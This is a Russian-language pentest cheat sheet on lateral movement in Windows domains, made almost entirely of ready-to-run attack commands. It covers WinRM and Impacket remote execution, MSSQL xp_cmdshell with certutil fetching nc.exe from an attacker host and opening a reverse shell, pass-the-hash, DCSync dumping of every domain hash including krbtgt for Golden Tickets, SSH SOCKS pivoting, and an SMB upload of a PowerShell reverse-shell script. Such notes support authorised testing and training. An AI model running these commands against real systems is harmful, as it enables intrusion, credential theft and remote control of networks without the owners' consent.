[← назад](README.md)

# Lateral Movement

## RDP
```bash
xfreerdp /v:<target> /u:<user> /p:'<password>'
```

## WinRM
```bash
evil-winrm -i <target> -u <user> -p '<password>'
```

## Impacket exec-семейство (с валидным Kerberos ticket, `-k -no-pass`)
```bash
export KRB5CCNAME=<ticket>.ccache
impacket-smbexec -k -no-pass <domain>/<user>@<target-fqdn>
impacket-wmiexec -k -no-pass <domain>/<user>@<target-fqdn>
```
С паролем напрямую (без Kerberos):
```bash
impacket-wmiexec <domain>/<user>:<password>@<target>
impacket-smbexec <domain>/<user>:<password>@<target>
```

## MSSQL → xp_cmdshell
```bash
impacket-mssqlclient -windows-auth -debug <domain>/<user>:<password>@<target>
# в консоли SQL:
enable_xp_cmdshell
xp_cmdshell whoami /priv
xp_cmdshell powershell -command "<reverse shell one-liner>"
```
Если reverse shell не отрабатывает с первого раза — поднять локальный HTTP
и дотянуть `nc.exe`:
```bash
cd /usr/share/windows-binaries
python -m http.server
```
```
xp_cmdshell certutil -urlcache -split -f http://<attacker-ip>:8000/nc.exe C:/Users/Public/nc.exe
xp_cmdshell C:/Users/Public/nc.exe -e cmd.exe <attacker-ip> <port>
```

## Pass-the-Hash (NTLM-хэш вместо пароля)
Если получен NTLM-хэш (дамп SAM/LSASS/NTDS, но не пароль) — им можно
аутентифицироваться напрямую, без кракинга:
```bash
impacket-psexec '<domain>/<user>@<target>' -hashes :<ntlm_hash>
impacket-wmiexec '<domain>/<user>@<target>' -hashes :<ntlm_hash>
```
Формат `-hashes` — `<LM_hash>:<NT_hash>`; если LM-часть неизвестна/не
нужна — оставить пустой (`:<nt_hash>`), современные Windows LM не хранят.

## DCSync (реплицировать хэши всего домена через MS-DRSR)
Нужны права `Replicating Directory Changes` (обычно есть у Domain
Admins/DC, либо выданы отдельной учётке через ACL):
```bash
# снять NTLM-хэши всех доменных юзеров удалённо, не трогая NTDS.dit на диске
impacket-secretsdump '<domain>/<user>:<password>@<dc-ip>' -just-dc-ntlm

# то же самое из mimikatz (на самом DC/с правами DA):
# lsadump::dcsync /user:<domain>\krbtgt
```
`krbtgt` — отдельная цель интереса: его хэш позволяет собрать Golden
Ticket (полный, не ограниченный по времени доступ как любой юзер домена).

## Pivoting — доступ во внутреннюю сеть через скомпрометированный хост
Если на взломанной машине есть второй сетевой интерфейс/доступ к сети,
недоступной напрямую с атакующей машины — поднять SOCKS-прокси через SSH
(если на хосте есть SSH-доступ под валидным юзером):
```bash
ssh -f -N -D 1080 <user>@<pivot-host>
```
`-D 1080` — динамический port-forward (SOCKS5-прокси на `localhost:1080`)
`-f -N` — уйти в фон, не выполнять команду на хосте. Дальше через
`proxychains` (`proxychains nmap ...`, `proxychains impacket-wmiexec ...`)
можно обращаться к хостам внутренней сети так, будто вы сидите на
pivot-хосте.

## Файл-шары как канал для payload'ов (put/get)
```bash
smbclient -U <user> //<target>/<share>
# put Invoke-PowerShellTcp.ps1
# get system.txt
```
